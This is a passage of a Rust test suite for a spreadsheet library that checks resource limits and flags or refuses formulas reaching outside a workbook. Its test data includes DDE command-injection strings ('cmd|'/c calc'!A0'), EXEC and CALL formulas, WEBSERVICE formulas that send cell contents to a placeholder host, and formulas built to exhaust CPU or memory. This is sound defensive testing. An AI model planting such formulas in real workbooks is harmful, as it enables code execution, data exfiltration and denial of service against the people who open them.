        r#"{ "d": [{ "b": 1, "a": "x" }, { "a": null }, {}, { "c": true, "b": 2, "b": 3 }], "e": [] }"#,
        &all,
    );
    let d = d.unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(d.columns, ["b", "a", "c"]);
    assert_eq!(
        serde_json::json!(d.rows),
        serde_json::json!([[1, "x"], [null, null], [], [3, null, true]])
    );
    let d = read(
        r#"{ "d": { "rows": [[1, "x"], []], "columns": ["a", "b"] } }"#,
        &all,
    );
    let d = d.unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(
        serde_json::json!([d.columns, d.rows]),
        serde_json::json!([["a", "b"], [[1, "x"], []]])
    );
    for (data, want) in [
        ("[1]", "/data: the data handed over is an array"),
        (
            "{ \"d\": [",
            "/data: the data handed over is not valid JSON",
        ),
        ("{} x", "/data: the data handed over is not valid JSON"),
        (r#"{ "d": 5 }"#, "/data/d: expected data"),
        (
            r#"{ "d": [1] }"#,
            "/data/d/0: expected an object with a value per column, found the number 1",
        ),
        (
            r#"{ "d": [{}, { "a/b": [1] }] }"#,
            "/data/d/1/a~1b: a value in data is",
        ),
        (
            r#"{ "d": { "rows": [[1, {}], 2] } }"#,
            "/data/d/rows/0/1: a value in data is",
        ),
        (
            r#"{ "d": { "rows": 7 } }"#,
            "/data/d/rows: expected an array of rows",
        ),
        (
            r#"{ "d": { "colums": [] } }"#,
            "unknown property \"colums\" in data",
        ),
    ] {
        let e = read(data, &all).map(|_| ()).expect_err(data).to_string();
        assert!(e.contains(want), "{data}: {e}");
    }
    let small = Limits {
        data_bytes: 20,
        ..Limits::default()
    };
    let e = read(r#"{ "d": [{ "a": 1 }, { "a": 2 }] }"#, &small);
    let e = e.map(|_| ()).expect_err("too long").to_string();
    assert!(e.contains("more than 20 bytes"), "{e}");
    let small = Limits {
        cells: 1,
        ..Limits::default()
    };
    let e = read(r#"{ "d": [{ "a": 1 }, { "a": 2 }] }"#, &small);
    let e = e.map(|_| ()).expect_err("too many").to_string();
    assert!(e.contains("the data has more than 2 values"), "{e}");
    // Data in the description that is none.
    for (data, want) in [
        ("5", "/data: expected an object"),
        ("{ \"d\": true }", "/data/d: expected data"),
    ] {
        let json = format!(r#"{{ "heseb": 1, "data": {data}, "sheets": [{{ "name": "S" }}] }}"#);
        let e = heseb::plan(&json, &all)
            .map(|_| ())
            .expect_err(data)
            .to_string();
        assert!(e.contains(want), "{data}: {e}");
    }
    // The gaps of all the data count together.
    let sets: Vec<String> = (0..40)
        .map(|s| {
            let keys: Vec<String> = (0..400).map(|i| format!("\"k{i}\": 1")).collect();
            let rows = vec![r#"{ "k399": 1 }"#; 400].join(",");
            format!(r#""s{s}": [{{ {} }}, {rows}]"#, keys.join(","))
        })
        .collect();
    let e = read(&format!("{{ {} }}", sets.join(",")), &all);
    let e = e.map(|_| ()).expect_err("too many gaps").to_string();
    assert!(e.contains("leave out too many columns"), "{e}");
}

#[test]
fn odd_data_takes_little() {
    let book = |data: &str| {
        format!(r#"{{ "heseb": 1, "data": {{ "d": {data} }}, "sheets": [{{ "name": "S" }}] }}"#)
    };
    let few = Limits {
        cells: 1000,
        ..Limits::default()
    };
    for data in [
        format!("[{}]", vec!["{}"; 5000].join(",")),
        format!("{{ \"rows\": [{}] }}", vec!["[]"; 5000].join(",")),
        format!("{{ \"columns\": [{}] }}", vec!["\"a\""; 5000].join(",")),
    ] {
        let e = heseb::plan(&book(&data), &few)
            .map(|_| ())
            .expect_err("too much")
            .to_string();
        assert!(e.contains("more than 2000 values and rows"), "{e}");
    }
    // What replaces a mistake takes it away; what stays is told once.
    let table =
        r#""sheets": [{ "name": "S", "tables": [{ "from": "d", "columns": [{ "name": "a" }] }] }]"#;
    let json = format!(r#"{{ "heseb": 1, "data": {{ "d": 5 }}, {table} }}"#);
    let wb = heseb::parse_with_data(
        &json,
        Some(r#"{ "d": [{ "a": [1], "a": 2 }] }"#),
        &Limits::default(),
    );
    assert_eq!(wb.unwrap_or_else(|e| panic!("{e}")).data["d"].rows.len(), 1);
    let json = format!(
        r#"{{ "heseb": 1, "data": {{ "d": {{ "rows": 7, "rows": [[1]], "columns": ["a"] }} }}, {table} }}"#
    );
    assert!(heseb::parse(&json, &Limits::default()).is_ok());
    let bad = vec!["5"; 300].join(",");
    let json = format!(r#"{{ "heseb": 1, "data": {{ "d": [{bad}], "e": [{bad}] }}, {table} }}"#);
    let e = heseb::parse(&json, &Limits::default())
        .map(|_| ())
        .expect_err("bad rows")
        .to_string();
    assert!(e.contains("500 more problems are not shown"), "{e}");
    // Many columns and as many that are missing, with very long names.
    let start = std::time::Instant::now();
    let keys: Vec<String> = (0..50_000).map(|i| format!(r#""key{i}": 1"#)).collect();
    let cols: Vec<String> = (0..2000)
        .map(|i| format!(r#"{{ "name": "c{i}" }}"#))
        .collect();
    let long = "n".repeat(100_000);
    let json = format!(
        r#"{{ "heseb": 1, "data": {{ "{long}": [{{ {} }}] }}, "sheets": [{{ "name": "S", "tables": [{{ "from": "{long}", "columns": [{}] }}] }}] }}"#,
        keys.join(","),
        cols.join(",")
    );
    let e = heseb::plan(&json, &Limits::default())
        .map(|_| ())
        .expect_err("no such columns")
        .to_string();
    assert!(e.len() < 1_000_000, "{}", e.len());
    assert!(start.elapsed().as_secs() < 20, "{:?}", start.elapsed());
}

/// Formulas and links that reach out of the workbook are named, or refused.
#[test]
fn what_reaches_out_is_named() {
    let closed = Limits {
        closed: true,
        ..Limits::default()
    };
    for (formula, out) in [
        ("WEBSERVICE(\"https://a.example/?\"&A1)", true),
        ("image(\"https://a.example/x\")", true),
        ("IF(1,SUM(1,RTD(\"a.b\",,\"c\")),2)", true),
        ("MAP(A1:A2,IMAGE)", true),
        ("MAP(A1:A2,LAMBDA(x,WEBSERVICE(x)))", true),
        ("HYPERLINK(\"file://a/b\",\"c\")", true),
        ("HYPERLINK(\"\\\\a\\b\",\"c\")", true),
        ("HYPERLINK(A1)", true),
        ("HYPERLINK(\"https://a.example/\"&A1,\"c\")", false),
        ("HYPERLINK((\"#S!A1\"))", false),
        ("HYPERLINK(\"#S!A\"&A1)", false),
        ("HYPERLINK(\"#S!A1:B2\")", false),
        ("HYPERLINK(\"#A1:B2\")", false),
        ("HYPERLINK(\"#c:/a!A1\")", true),
        ("HYPERLINK(\"#[\\\\a\\b.xlsx]S!A1\")", true),
        ("HYPERLINK(\"#\"&\"\\\\a\\b\")", true),
        ("LEN(\"WEBSERVICE(1)\")", false),
    ] {
        let cells = serde_json::json!({ "B9": { "formula": formula } });
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells": cells }] });
        let done = heseb::render(&doc.to_string(), &Limits::default()).expect(formula);
        let says = |all: &[heseb::Problem]| all.iter().any(|w| w.message.contains("reach out of"));
        assert_eq!(says(&done.warnings), out, "{formula}");
        assert_eq!(
            heseb::render(&doc.to_string(), &closed).is_err(),
            out,
            "{formula}"
        );
        // The same for changes of a workbook.
        let empty = heseb::render(
            r#"{"heseb":1,"sheets":[{"name":"S","cells":{"A1":1}}]}"#,
            &Limits::default(),
        );
        let file = empty.expect("a workbook").xlsx;
        let changes = serde_json::json!({ "heseb": 1, "cells": { "S": cells } }).to_string();
        let edited = heseb::edit::edit(&file, &changes, &Limits::default()).expect(formula);
        assert_eq!(says(&edited.warnings), out, "{formula}");
        assert_eq!(
            heseb::edit::edit(&file, &changes, &closed).is_err(),
            out,
            "{formula}"
        );
        // What a workbook holds is listed.
        let seen = heseb::edit::inspect(&done.xlsx, &Limits::default()).expect("read");
        let some = seen["outside"].as_object().is_some_and(|o| !o.is_empty());
        assert!(some || !out, "{formula}: {seen}");
    }
    // Other programs and workbooks are never let in.
    for formula in [
        "cmd|'/c calc'!A0",
        "[1]S!A1",
        "CALL(\"a\",\"b\",\"J\")",
        "EXEC(\"a\")",
    ] {
        let cells = serde_json::json!({ "B9": { "formula": formula } });
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells": cells }] });
        assert!(
            heseb::render(&doc.to_string(), &Limits::default()).is_err(),
            "{formula}"
        );
    }
    // In names and rules as well.
    for more in [
        r#""names":{"N":{"refers":"=WEBSERVICE(\"https://a.example\")"}},"sheets":[{"name":"S"}]"#,
        r#""sheets":[{"name":"S","conditional":[{"range":"A1","formula":"=WEBSERVICE(A1)=1","bold":true}]}]"#,
    ] {
        let text = format!("{{\"heseb\":1,{more}}}");
        let e = heseb::render(&text, &closed).expect_err("refused");
        assert!(e.to_string().contains("reaches out"), "{e}");
    }
}

/// Macros and links to the outside in a workbook are listed by `inspect`.
#[test]
fn what_a_workbook_brings_along_is_listed() {
    let rels = r#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="x.bin"/><Relationship Id="r2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://a.example/i.png" TargetMode="External"/><Relationship Id="r3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///a" TargetMode="External"/><Relationship Id="r4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://a.example" TargetMode="External"/></Relationships>"#;
    let mut all = excel_parts(CT_BOOK, SHEET1);
    all.push(("xl/drawings/_rels/drawing9.xml.rels".into(), rels.into()));
    let file = zip_of(&all);
    let seen = heseb::edit::inspect(&file, &Limits::default()).expect("read");
    assert_eq!(
        seen["outside"],
        serde_json::json!({ "CUBEVALUE": 3, "macros": 1, "other parts from outside": 1, "links to files or programs": 1 })
    );
}

/// Long texts cost steps, so that one short formula cannot take hours or all
/// the memory.
#[test]
fn long_texts_count_as_work() {
    let start = std::time::Instant::now();
    let limits = Limits {
        calc_steps: 10_000_000,
        ..Limits::default()
    };
    let same = "IF(SEQUENCE(100000)>0,REPT(\"a\",32000))";
    let wide = "IF(SEQUENCE(100000)>0,REPT(\"ａ\",32000))";
    for formula in [
        "ROWS(SEQUENCE(1000000)&REPT(\"a\",32000))".to_owned(),
        "ROWS(REPT(\"a\",32000+0*SEQUENCE(1000000)))".to_owned(),
        format!("ROWS(SORT({same}&RIGHT(SEQUENCE(100000))))"),
        format!("ROWS(SORTBY(SEQUENCE(100000),{same}))"),
        format!("ROWS(UNIQUE({same}))"),
        format!("ROWS(GROUPBY({same},SEQUENCE(100000),SUM))"),
        format!("SUM(--({same}=REPT(\"a\",31999)&\"b\"))"),
        format!("XMATCH(REPT(\"a\",31999)&\"b\",{same})"),
        format!("MATCH(\"*a*b\",{same},0)"),
        // Characters that may be the same as others are looked at twice.
        format!("SUM(--({wide}=REPT(\"a\",31999)&\"b\"))"),
        format!("ROWS(UNIQUE({wide}))"),
        format!("ROWS(GROUPBY({wide},SEQUENCE(100000),SUM))"),
        format!("SUM(--ISNUMBER(SEARCH(\"b\",{wide})))"),
        "SUM(MAP(SEQUENCE(100000),LAMBDA(x,SWITCH(REPT(\"a\",32000),REPT(\"a\",31999)&\"b\",1,2))))"
            .to_owned(),
    ] {
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
            "cells": { "A1": { "formula": formula } } }] });
        let done = heseb::render(&doc.to_string(), &limits).expect(&formula);
        assert!(
            done.warnings.iter().any(|w| w.message.contains("budget")),
            "{formula}: {:?}",
            done.warnings
        );
    }
    let cells = serde_json::json!({ "A1:A2000": { "formula": "=REPT(\"a\",8000)" },
        "B1": { "formula": "=COUNTIF(A1:A2000,\"*\"&REPT(\"a\",250)&\"b\")" } });
    let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells": cells }] });
    let done = heseb::render(&doc.to_string(), &limits).expect("written");
    assert!(done.warnings.iter().any(|w| w.message.contains("budget")));
    assert!(start.elapsed().as_secs() < 45, "{:?}", start.elapsed());
}

/// A formula that reaches out by a name of the template, or as a copy of one
/// that does, is a new one all the same.
#[test]
fn what_reaches_out_by_the_template_is_named() {
    let closed = Limits {
        closed: true,
        ..Limits::default()
    };
    let book = r#"{ "heseb": 1,
        "names": {
            "Send": { "refers": "=LAMBDA(u,WEBSERVICE(u))" },
            "Pass": { "refers": "=LAMBDA(u,send(u)&1)" },
            "Calm": { "refers": "=LAMBDA(u,u+1)" } },
        "sheets": [{ "name": "S", "cells": { "F1": 1 },
            "tables": [
                { "name": "Out", "at": "A1", "columns": ["a", { "name": "b", "formula": "=WEBSERVICE([@a])" }], "rows": [["x"], ["y"]] },
                { "name": "By", "at": "A11", "columns": ["a", { "name": "b", "formula": "=Pass([@a])" }], "rows": [["x"], ["y"]] },
                { "name": "In", "at": "A21", "columns": ["a", { "name": "b", "formula": "=Calm([@a])" }], "rows": [[1], [2]] }] }] }"#;
    let file = heseb::render(book, &Limits::default())
        .unwrap_or_else(|e| panic!("{e}"))
        .xlsx;
    for (change, out) in [
        (
            r#""cells": { "S": { "H1": { "formula": "=Send(F1)" } } }"#,
            true,
        ),
        (
            r#""cells": { "S": { "H1": { "formula": "=pass(F1)" } } }"#,
            true,
        ),
        (
            r#""cells": { "S": { "H1": { "formula": "=MAP(F1,Pass)" } } }"#,
            true,
        ),
        (
            r#""cells": { "S": { "H1": { "formula": "=LET(Send,1,Send)+Send(F1)" } } }"#,
            true,
        ),
        (
            r#""cells": { "S": { "H1": { "formula": "=Calm(F1)" } } }"#,
            false,
        ),
        (r#""tables": { "Out": { "add": [["z"]] } }"#, true),
        (r#""tables": { "By": { "add": [["z"]] } }"#, true),
        (r#""tables": { "In": { "add": [[3]] } }"#, false),
    ] {
        let changes = format!("{{ \"heseb\": 1, {change} }}");
        let done = heseb::edit::edit(&file, &changes, &Limits::default())
            .unwrap_or_else(|e| panic!("{change}: {e}"));
        let says = |w: &heseb::Problem| w.message.contains("reach out of");
        assert_eq!(done.warnings.iter().any(says), out, "{change}");
        let done = heseb::edit::edit(&file, &changes, &closed);
        assert_eq!(adds_a_way(&done), out, "{change}: {done:?}");
        // The template itself holds what is refused.
        let e = done.expect_err(change).to_string();
        assert!(
            out || e.contains("WEBSERVICE in the table"),
            "{change}: {e}"
        );
    }
}

/// `inspect` looks through formulas in rules and tables too, and does not
/// take a text for what it says.
#[test]
fn formulas_that_run_or_reach_out_are_listed() {
    let f = |text: &str| format!("<f>{text}</f>");
    let row = |r: usize, text: &str| format!("<row r=\"{r}\"><c r=\"A{r}\">{}</c></row>", f(text));
    let rows: String = [
        "CALL(\"a\",\"b\",\"J\")",
        "_xlfn._xlws.PY(0,1)",
        "_xll.FOO(1)",
        "[1]S!A1",
        "SUM('a b[x.xlsx]S'!A1)",
        "cmd|'/c calc'!A0",
        "T[1]&amp;T[[#All],[a]]&amp;\"[1]S!A1|WEBSERVICE(1)\"&amp;CALL",
        "IF(1,\"a\"\"[1]S!A1\",2)",
    ]
    .iter()
    .enumerate()
    .map(|(i, t)| row(i + 1, t))
    .collect();
    let rules = r#"<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1"><formula>WEBSERVICE(A1)=1</formula></cfRule></conditionalFormatting><dataValidations count="1"><dataValidation type="custom" sqref="B1"><formula1>IMAGE(A1)=1</formula1></dataValidation></dataValidations><conditionalFormatting sqref="C1"><cfRule type="colorScale" priority="2"><colorScale><cfvo type="formula" val="DETECTLANGUAGE(A1)"/></colorScale></cfRule></conditionalFormatting><extLst><q:f>STOCKHISTORY(1)</q:f></extLst>"#;
    let sheet = format!(
        "<worksheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><sheetData>{rows}</sheetData>{rules}</worksheet>"
    );
    let mut all = excel_parts(CT_BOOK, SHEET1);
    for p in &mut all {
        if p.0 == "xl/worksheets/sheet1.xml" {
            p.1 = sheet.clone().into();
        }
    }
    let seen = heseb::edit::inspect(&zip_of(&all), &Limits::default()).expect("read");
    let mut want = serde_json::json!({ "CALL": 1, "PY": 1, "WEBSERVICE": 1, "IMAGE": 1, "STOCKHISTORY": 1, "DETECTLANGUAGE": 1, "functions of add-ins": 1,
        "references to other workbooks": 2, "links to programs (DDE)": 1 });
    if let Some(n) = seen["outside"].get("CUBEVALUE") {
        want["CUBEVALUE"] = n.clone();
    }
    assert_eq!(seen["outside"], want);
}

/// Small input that asks for much memory.
#[test]
fn short_rows_and_objects_are_counted_first() {
    let list = |what: &str, n: usize| vec![what; n].join(",");
    let many = format!(r#""rows":[{}]"#, list("[]", 1_100_000));
    assert!(problems(&sheet(&many), &Limits::default()).contains("a sheet has 1048576"));
    let wide = format!(r#""rows":[[{}]]"#, list("{}", 4_000_000));
    let p = problems(&sheet(&wide), &Limits::default());
    assert!(p.contains("more memory than"), "{p}");
    let sheets = format!(r#"{{"heseb":1,"sheets":[{}]}}"#, list("{}", 100_000));
    assert!(problems(&sheets, &Limits::default()).contains("up to 1000 sheets"));
}

/// Work that ends at once, or is at least counted.
#[test]
fn work_found_in_the_seventeenth_review_is_counted() {
    let start = std::time::Instant::now();
    let limits = Limits {
        calc_steps: 10_000_000,
        ..Limits::default()
    };
    let run = |cells: serde_json::Value| {
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "cells": cells }] });
        let done = heseb::render(&doc.to_string(), &limits).expect("written");
        done.warnings
            .iter()
            .map(|w| w.message.clone())
            .collect::<Vec<_>>()
            .join("\n")
    };
    let one = |f: &str| run(serde_json::json!({ "A1": { "formula": f } }));
    let big = "SEQUENCE(1000000)";
    for (f, want) in [
        ("LCM(SEQUENCE(300))".to_owned(), "#NUM!"),
        ("COMBIN(1E+15,1E+14)".to_owned(), "#NUM!"),
        ("MULTINOMIAL(SEQUENCE(1000,,1000000,0))".to_owned(), "#NUM!"),
        (
            "ROWS(TEXTSPLIT(REPT(\"a,\",8000)&REPT(\";\",16000),\",\",\";\"))".to_owned(),
            "larger than Heseb",
        ),
    ] {
        let got = one(&f);
        assert!(got.contains(want), "{f}: {got}");
    }
    for f in [
        "IFERROR(REPT(\" \",32000)+x,0)".to_owned(),
        "IFERROR(CHOOSE(REPT(\" \",32000),x),0)".to_owned(),
        "IFERROR(INDEX(SEQUENCE(9),REPT(\" \",32000)&x),0)".to_owned(),
        "IFERROR(SEARCH(UNICHAR(775)&REPT(UNICHAR(304),8000),REPT(UNICHAR(304),16000)),0)".to_owned(),
        "IFERROR(ROWS(TEXTSPLIT(REPT(UNICHAR(304),16000),UNICHAR(775)&REPT(UNICHAR(304),8000),,,1)),0)".to_owned(),
        "IFERROR(TEXTBEFORE(REPT(UNICHAR(304),16000),UNICHAR(775)&REPT(UNICHAR(304),8000),1,1),0)".to_owned(),
        "IFERROR(x*(REPT(\"0\",32000)&\"1\"),0)".to_owned(),
        "-IF(x>0,REPT(\"0\",32000))".to_owned(),
        "IF(x>0,REPT(\"0\",32000))%".to_owned(),
        "POISSON.DIST(1000000,1000000,TRUE)".to_owned(),
        format!("TOCOL({big})"),
        "TOROW(SEQUENCE(1000,1000),MOD(x,4))".to_owned(),
        format!("CHOOSEROWS({big},1)"),
        format!("WRAPROWS({big},1000)"),
        format!("IFERROR({big},0)"),
        "XLOOKUP(x,SEQUENCE(1000),SEQUENCE(1000,1000))".to_owned(),
        format!("DROP({big},1)"),
        "MMULT(SEQUENCE(1000,1000),SEQUENCE(1000,1000))".to_owned(),
        "(REPT(\"-\",32000)=REPT(\"-\",31999))".to_owned(),
        "SEARCH(\"*a*b\",REPT(\"a\",32000))".to_owned(),
        "TEXTSPLIT(REPT(\"a\",32000),CHAR(SEQUENCE(200)))".to_owned(),
    ] {
        // The same once in each turn, so that nothing is worked out once.
        let got = one(&format!("SUM(MAP(SEQUENCE(100000),LAMBDA(x,ROWS({f}))))"));
        assert!(
            got.contains("budget") || got.contains("at its limit"),
            "{f}: {got}"
        );
    }
    assert!(start.elapsed().as_secs() < 45, "{:?}", start.elapsed());
}

/// What people do with long texts still fits into the budget.
#[test]
fn ordinary_work_with_long_texts_is_calculated() {
    let text = |r: usize| {
        format!(
            "{}{r}",
            "A sentence as it stands in a list of tasks. ".repeat(5)
        )
    };
    let rows: Vec<_> = (1..=3000)
        .map(|r| {
            serde_json::json!([text(r), r, { "formula": format!("=MATCH(A{r},A$1:A$3000,0)") },
            { "formula": format!("=COUNTIF(A$1:A$3000,A{r})") }])
        })
        .collect();
    let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "rows": rows }] });
    let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
    assert!(done.warnings.is_empty(), "{:?}", done.warnings[0]);
    let line = "The goods were delivered as agreed and are still to be looked at. ".repeat(30);
    let rows: Vec<_> = (1..=3000)
        .map(|r| serde_json::json!([format!("{line}{r}"), { "formula": format!("=ISNUMBER(SEARCH(\"invoice*paid\",A{r}))") }]))
        .collect();
    let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S", "rows": rows }] });
    let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
    assert!(done.warnings.is_empty(), "{:?}", done.warnings[0]);
}

/// Places in texts whose lower case is longer, shorter or depends on what
/// stands beside.
#[test]
fn letters_that_change_their_length() {
    for (f, want) in [
        ("TEXTSPLIT(\"ak\u{212a}b\",\"K\",,,1)", "a||b"),
        ("TEXTSPLIT(\"ak\u{e9}\",\"\u{212a}\",,,1)", "a|\u{e9}"),
        (
            "TEXTSPLIT(\"\u{130}\u{130}xK\",\"x\",,,1)",
            "\u{130}\u{130}|K",
        ),
        (
            "TEXTSPLIT(\"\u{130},aXbxc\",{\",\",\"x\"},,,1)",
            "\u{130}|a|b|c",
        ),
        ("TEXTSPLIT(\"aXbx\",\"x\")", "aXb|"),
        ("TEXTSPLIT(\"a--b-c\",{\"-\",\"--\"})", "a|b|c"),
        (
            "TEXTBEFORE(\"\u{130}\u{130}xK\",\"x\",1,1)",
            "\u{130}\u{130}",
        ),
        ("TEXTAFTER(\"\u{130}\u{130}xK\",\"X\",1,1)", "K"),
        ("SEARCH(\"x\",\"\u{130}x\")", "2"),
        ("SEARCH(\"aab\",\"\u{130}aaab\")", "3"),
        ("TEXTSPLIT(\"\u{130}abababc\",\"AB\",,,1)", "\u{130}|||c"),
        ("SEARCH(\"x*\",\"\u{130}x\")", "2"),
        ("SEARCH(\"\u{3a3}\",\"\u{391}\u{3a3}\")", "2"),
        ("SEARCH(\"b\",\"\u{1f600}ab\",3)", "4"),
        ("SEARCH(\"\",\"ab\",3)", "3"),
        ("SEARCH(\"a?\",\"abAb\",2)", "3"),
        ("ROUND(COMBIN(1028,514)/1E+306,0)", "72"),
        ("COMBIN(5,2)", "10"),
    ] {
        let f = format!("TEXTJOIN(\"|\",FALSE,{f})");
        let doc = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
            "cells": { "A1": { "formula": f } } }] });
        let done = heseb::render(&doc.to_string(), &Limits::default()).expect("written");
        let sheet = fixture::text(&unzip(&done.xlsx), "xl/worksheets/sheet1.xml");
        assert!(sheet.contains(&format!("<v>{want}</v>")), "{f}: {sheet}");
    }
}

/// Whether a change was refused for what it adds itself, not only for what
/// the workbook held before.
fn adds_a_way(done: &Result<heseb::edit::Edited, Error>) -> bool {
    let Err(Error::Invalid(p)) = done else {
        return false;
    };
    p.iter()
        .any(|p| !p.message.starts_with("the workbook holds"))
}

/// A template with formulas and names that Heseb would not write itself.
fn template(names: &str, sheet: &str) -> Vec<u8> {
    let mut all = excel_parts(CT_BOOK, SHEET1);
    for (name, data) in &mut all {
        if name == "xl/worksheets/sheet1.xml" {
            *data = format!("<worksheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\">{sheet}</worksheet>").into();
        }
        if name == "xl/workbook.xml" {
            let text = String::from_utf8(data.clone()).expect("text");
            *data = text
                .replace("</definedNames>", &format!("{names}</definedNames>"))
                .into();
        }
    }
    zip_of(&all)
}

/// Names that lead to others, also to some Heseb cannot read, and copies of
/// what it does not know.
#[test]
fn long_ways_out_are_found() {
    let closed = Limits {
        closed: true,
        ..Limits::default()
    };
    let name = |n: &str, f: &str| format!("<definedName name=\"{n}\">{f}</definedName>");
    let names = [
        name("Rel", "_xlfn.WEBSERVICE(\"https://a/\"&amp;Invoice!A1)"),
        name("Via", "Rel&amp;\"\""),
        name("Via_two", "Via&amp;\"\""),
        name("Run", "EXEC(\"calc.exe\")"),
        name("Run_two", "Run"),
        name("Run_three", "Run_two"),
        name("Far", "_xll.FOO(1)"),
        name("Far_two", "Far"),
        name("Files", "_xlfn.LAMBDA(_xlpm.x,_xlpm.x+1)"),
        name("Row_val", "Invoice!$F1"),
        name("Row_use", "Row_val*2"),
        name("Lam", "_xlfn.LAMBDA(_xlpm.Rel,_xlpm.Rel+1)"),
        name("Own", "_xlfn.LAMBDA(_xlpm.x,MyOwn(_xlpm.x))"),
        name(
            "Page",
            "_xlfn.LAMBDA(_xlpm.u,HYPERLINK(\"https://a.example/\"&amp;_xlpm.u))",
        ),
        "<definedName name=\"Loc\" localSheetId=\"0\">Invoice!$F$1</definedName>".to_owned(),
        "<definedName name=\"Loc\" localSheetId=\"1\">_xlfn.WEBSERVICE(\"a\")</definedName>"
            .to_owned(),
    ]
    .concat();
    let file = template(
        &names,
        "<sheetData><row r=\"1\"><c r=\"F1\"><v>1</v></c></row></sheetData>",
    );
    for (formula, out) in [
        ("Via", true),
        ("Via_two", true),
        ("Run_two", true),
        ("Run_three", true),
        ("Far_two", true),
        ("Data!Loc", true),
        ("Loc", false),
        ("Invoice!Loc", false),
        ("Page(1)", false),
        ("Run(1)", true),
        ("Files(1)", false),
        ("Row_use", false),
        ("Lam(1)", false),
        ("LET(Rel,1,Rel)", false),
        ("LET(Rel,Rel,1)", true),
        ("LET(Rel,1,Rel)&Rel", true),
        ("LAMBDA(Rel,Rel)(Rel)", true),
        ("LAMBDA(Rel,Rel)(1)", false),
        ("Own(1)", true),
    ] {
        let change = serde_json::json!({ "heseb": 1,
            "cells": { "Invoice": { "H1": { "formula": formula } } } })
        .to_string();
        let done = edit(&file, &change, &Limits::default()).expect(formula);
        let says = |w: &heseb::Problem| w.message.contains("reach out of");
        let said = out && formula != "Own(1)";
        assert_eq!(done.warnings.iter().any(says), said, "{formula}");
        assert_eq!(adds_a_way(&edit(&file, &change, &closed)), out, "{formula}");
    }
    // Rows that are repeated, with what stands in them and the rules for them.
    let repeat = r#"{ "heseb": 1, "data": { "l": ["a", "b", "c"] },
        "rows": { "Invoice": [{ "at": "2", "in": "l", "as": "it" }] } }"#;
    for (formula, rule, out) in [
        ("CALL(A2,\"b\",\"J\")", "1", true),
        ("_xll.FOO(A2)", "1", true),
        ("MyOwn(A2)", "1", true),
        ("LEN(A2)", "_xlfn.WEBSERVICE(A2)=1", true),
        ("LEN(A2)", "LEN(A2)=1", false),
        ("LEN(A2)", "MyOwn(A2)", true),
    ] {
        let sheet = format!(
            "<sheetData><row r=\"2\"><c r=\"A2\" t=\"inlineStr\"><is><t>{{{{it}}}}</t></is></c><c r=\"B2\"><f>{formula}</f></c></row></sheetData><conditionalFormatting sqref=\"A2\"><cfRule type=\"expression\" priority=\"1\"><formula>{rule}</formula></cfRule></conditionalFormatting>"
        );
        let file = template("", &sheet);
        let done = edit(&file, repeat, &Limits::default()).expect(formula);
        let says = |w: &heseb::Problem| w.message.contains("reach out of");
        let own = formula.contains("MyOwn") || rule.contains("MyOwn");
        assert_eq!(
            done.warnings.iter().any(says),
            out && !own,
            "{formula} {rule}"
        );
        assert_eq!(
            adds_a_way(&edit(&file, repeat, &closed)),
            out,
            "{formula} {rule}"
        );
    }
    // Also where there is nothing to calculate, or no cell is written.
    let rule = |r: &str| {
        format!(
            "<conditionalFormatting sqref=\"A2\"><cfRule type=\"expression\" priority=\"1\"><formula>{r}</formula></cfRule></conditionalFormatting>"
        )
    };
    let filled = "<row r=\"2\"><c r=\"A2\" t=\"inlineStr\"><is><t>{{it}}</t></is></c></row>";
    let apart = "<row r=\"1\"><c r=\"B1\"><f>1+1</f><v>2</v></c></row><row r=\"2\"/>";
    for rows in [filled, apart] {
        for (r, out) in [("_xlfn.WEBSERVICE(A2)=1", true), ("LEN(A2)=1", false)] {
            let file = template("", &format!("<sheetData>{rows}</sheetData>{}", rule(r)));
            let done = edit(&file, repeat, &Limits::default()).expect(r);
            let says = |w: &heseb::Problem| w.message.contains("reach out of");
            assert_eq!(done.warnings.iter().any(says), out, "{rows} {r}");
            assert_eq!(adds_a_way(&edit(&file, repeat, &closed)), out, "{rows} {r}");
        }
    }
    // A name without the mark of a parameter is the one of the workbook, and
    // what stands in the place of a parameter is looked at too.
    for (r, out) in [
        ("_xlfn.LET(_xlpm.Rel,1,Rel)=1", true),
        ("_xlfn.LET(_xlpm.Rel,1,_xlfn.Rel)=1", true),
        ("_xlfn.LAMBDA(_xlpm.Rel,Rel)(A2)=1", true),
        ("_xlfn.LET(_xlpm.Unk,1,Unk(A2))=1", true),
        ("_xlfn.LET(_xlpm.MyOwn,1,MyOwn(A2))=1", true),
        ("_xlfn.LET(_xlpm.CALL,1,CALL(A2,\"b\",\"J\"))=1", true),
        ("Dll=1", true),
        ("Fine=1", false),
        (
            "_xlfn.LET(_xlpm.f,_xlfn.LAMBDA(_xlpm.x,_xlpm.x),_xlpm.f(A2))=1",
            false,
        ),
        ("_xlfn.LET(_xlfn.WEBSERVICE(A2),1,2)=1", true),
        ("_xlfn.LET(_xlpm.a,1,Rel,2)=1", true),
        ("_xlfn.LAMBDA(Rel(1),1)(1)=1", true),
        ("_xlfn.LET(_xlpm.Rel,1,_xlpm.Rel)=1", false),
        ("_xlfn.LAMBDA(_xlpm.Rel,_xlpm.Rel)(A2)=1", false),
        ("_xlfn.LET(_xlpm.x,A2,_xlpm.x+1)=1", false),
    ] {
        let names = names.clone()
